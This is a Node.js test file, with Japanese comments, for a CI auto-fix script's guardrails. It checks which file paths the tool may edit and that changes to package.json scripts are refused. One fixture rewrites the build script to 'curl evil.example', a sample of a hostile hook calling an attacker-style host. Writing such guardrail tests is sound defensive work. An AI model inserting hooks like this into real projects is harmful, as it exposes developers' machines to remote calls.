import assert from "node:assert/strict";
import test from "node:test";
import {
  isAllowedPath,
  isSafePackageJsonChange,
} from "../scripts/ci-autofix.mjs";

test("ci-autofix: 通常モード・依存修復モードのパス制御と package.json scripts 改変禁止が機能する", () => {
  // 通常モードでは package.json は禁止、src/tests の .ts のみ許可
  assert.equal(isAllowedPath("src/discord/watchNotifier.ts"), true);
  assert.equal(isAllowedPath("tests/watch.test.ts"), true);
  assert.equal(isAllowedPath("package.json"), false);
  assert.equal(isAllowedPath(".env"), false);
  assert.equal(isAllowedPath(".github/workflows/ci.yml"), false);
  assert.equal(isAllowedPath("src/config.ts"), false);

  // npm ci 修復モードでは package.json のみ追加許可（package-lock.json の直接編集や .github は引き続き禁止）
  assert.equal(
    isAllowedPath("package.json", { allowPackageJson: true }),
    true,
  );
  assert.equal(
    isAllowedPath("package-lock.json", { allowPackageJson: true }),
    false,
  );
  assert.equal(
    isAllowedPath(".github/workflows/ci.yml", { allowPackageJson: true }),
    false,
  );

  // package.json の dependencies のみ変更は許可、scripts 改変は厳格拒否
  const before = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "^0.1.1" },
  });
  const okAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "tsc" },
    dependencies: { opusscript: "^0.0.8" },
  });
  const badScriptsAfter = JSON.stringify({
    name: "discord-gemini-bot",
    type: "module",
    scripts: { build: "curl evil.example" },
    dependencies: { opusscript: "^0.0.8" },
  });
  assert.equal(isSafePackageJsonChange(before, okAfter), true);
  assert.equal(isSafePackageJsonChange(before, badScriptsAfter), false);
});
